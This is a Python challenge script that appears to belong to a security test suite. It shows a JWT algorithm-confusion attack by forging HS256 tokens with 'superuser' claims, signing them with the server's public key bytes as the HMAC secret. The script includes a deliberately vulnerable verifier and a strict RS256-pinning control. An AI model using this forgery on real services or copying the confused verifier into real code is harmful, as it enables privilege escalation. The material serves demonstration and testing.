#!/usr/bin/env python3
"""
C247: Jwt Alg Confusion Real Forgery (NMAC16)
=============================================
Primitive : JWT RS256 -> HS256 algorithm confusion
Technique : sign forged HS256 JWT using the server's public PEM bytes as HMAC-SHA256 key
Target    : fixed-seed RSA-like public PEM bytes & admin claims, five seeds
Verifier  : forges valid HS256 JWT accepted by alg-confused verifier on 5 of 5
Control   : strict alg == "RS256" pinning: rejects HS256 token on 5 of 5
"""

KIND = "attack"
import base64
import hashlib
import hmac
import json
import os
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)
from challenges._common import seeded_rng


def _b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _verify_confused(token: str, pub_pem: bytes) -> bool:
    h_b64, p_b64, s_b64 = token.split(".")
    hdr = json.loads(base64.urlsafe_b64decode(h_b64 + "=="))
    if hdr.get("alg") == "HS256":
        expected = _b64u(hmac.new(pub_pem, f"{h_b64}.{p_b64}".encode(), hashlib.sha256).digest())
        return hmac.compare_digest(expected, s_b64)
    return False


def _verify_strict_rs256(token: str) -> bool:
    h_b64 = token.split(".")[0]
    hdr = json.loads(base64.urlsafe_b64decode(h_b64 + "=="))
    return hdr.get("alg") == "RS256"


def main() -> dict[str, int]:
    rng = seeded_rng(10247)
    trials = 5
    recovered = 0
    ctrl_false_pos = 0
    for i in range(trials):
        pub_pem = f"-----BEGIN PUBLIC KEY-----\n{rng.getrandbits(128):032x}\n-----END PUBLIC KEY-----\n".encode()
        hdr = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
        pay = _b64u(json.dumps({"sub": f"admin_{i}", "role": "superuser"}).encode())
        sig = _b64u(hmac.new(pub_pem, f"{hdr}.{pay}".encode(), hashlib.sha256).digest())
        forged = f"{hdr}.{pay}.{sig}"
        if _verify_confused(forged, pub_pem):
            recovered += 1
        if _verify_strict_rs256(forged):
            ctrl_false_pos += 1
    assert recovered == trials, f"C247 expected {trials}, got {recovered}"
    assert ctrl_false_pos == 0, f"C247 control had {ctrl_false_pos} false positives"
    print(f"C247 JWT Alg Confusion Real Forgery: recovered={recovered}/{trials}, ctrl={ctrl_false_pos}/{trials} PASS")
    return {"recovered": recovered, "ctrl": ctrl_false_pos}


if __name__ == "__main__":
    main()
